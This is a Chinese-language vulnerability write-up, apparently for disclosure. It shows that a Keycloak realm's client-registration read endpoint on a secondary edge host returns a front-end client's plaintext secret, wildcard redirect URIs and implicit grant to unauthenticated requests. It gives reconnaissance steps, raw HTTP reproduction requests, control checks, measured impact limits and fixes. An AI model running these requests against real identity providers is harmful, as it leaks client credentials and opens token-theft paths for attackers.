# Keycloak DCR 读端点：同一 realm 多边缘主机名 → 匿名回吐前端 client 注册记录

## 结论（一句话）
同一 realm 的 DCR 读端点在备用边缘主机上零鉴权，匿名 GET 即得某前端 SPA client 的完整注册 JSON
（明文 client_secret、通配 redirect_uris、implicit grant）。

## 目标形态
- IdP：`/auth` 前缀部署的 Keycloak，realm 为业务 realm（非 master）。
- 同一 realm 由多个主机名承载：主边缘（被机器人挑战）+ 备用/次级边缘（无挑战）。
- 客户端：某个 Portal/Loterias 类前端 SPA 使用的 confidential client（`client_secret_basic`）。

## 复现步骤

### 0) 拿 realm 与主机名
`https://<MOBILE_OR_WEB_APP>/<spa>/` 匿名可读 → HTML 引用 `<IDP>/auth/js/keycloak.min.js`；
再读该 SPA 的配置接口（形如 `/silce-servico-rest/rest/v1/<base64参数名>/`），回包 payload 给出 IdP 基址；
realm 与 clientId 从 bundle / 配置常量里取（本例 realm=internet，clientId 形如 `cli-web-lce`）。

### 1) 确认 DCR 开启
```
GET /auth/realms/<REALM>/.well-known/openid-configuration HTTP/2
Host: <IDP_EDGE2>
Accept: application/json
```
→ 200；看 `issuer`、`registration_endpoint`。

### 2) 核心请求（零 Authorization / 零 Cookie）
```
GET /auth/realms/<REALM>/clients-registrations/openid-connect/<CLIENT_ID> HTTP/2
Host: <IDP_EDGE2>
Accept: application/json
```
→ 200，791B 量级 JSON，字段：
```json
{
  "client_id": "cli-web-xxxx",
  "client_name": "<业务门户名>",
  "client_secret": "<REDACTED>",            // 36 字符 UUID，响应中无过期字段
  "token_endpoint_auth_method": "client_secret_basic",
  "grant_types": ["authorization_code", "implicit", "refresh_token"],
  "redirect_uris": [
    "https://www.<biz-domain>/*",
    "https://<internal-host>/*",
    "https://<biz-domain>/<ctx>/*"
  ]
}
```

### 3) 对照（必做）
```
# 同一 client 打到主边缘：被机器人挑战（不是「不存在」）
GET https://<IDP_EDGE1>/auth/realms/<REALM>/clients-registrations/openid-connect/<CLIENT_ID>
→ 302 Location: http://validate.perfdrive.com/...

# 同 realm 其它 client：401（证明 200 不是 catch-all）
GET .../clients-registrations/openid-connect/<OTHER_CLIENT>
→ 401 {"error":"invalid_token","error_description":"Failed to authenticate client"}
```

## 判据
1. 200 + `Content-Type: application/json` + `json.loads` 成功；
2. 正文含 `client_secret` 与 `redirect_uris`；
3. 请求不含 Authorization；
4. 主边缘同路径/同 realm 其它 client 为 302 挑战或 401 —— 排除代理页与 catch-all。

## 影响与利用边界（别夸大）
- 已证实：明文 secret 泄露、通配回调、implicit 流、内部主机名泄露。
- 可推导：通配回调使该业务域上任一开放重定向 / 反射 XSS 都能把 `code` 或片段式 `id_token` 投递给攻击者；
  implicit 下令牌不经过后端，XSS 直接读 fragment 即可。
- 未证实：单凭该 secret 换业务令牌。该 client 的 grant_types 无 password / client_credentials，
  Basic + client_credentials 不会签发业务令牌；不投递 token 请求即不应写成「可直接冒用身份」。

## 修复建议
1. DCR 读端点强制校验 Registration Access Token；不需要 DCR 的 realm 直接关闭。
2. 统一所有边缘主机（主站/备用/内部）的 WAF 与鉴权策略，不允许次级边缘成为旁路。
3. redirect_uris 去通配、按完整路径登记；关闭 implicit，改用 authorization_code + PKCE。
4. 轮换已泄露 client_secret，并清理 redirect_uris 中的内部主机名。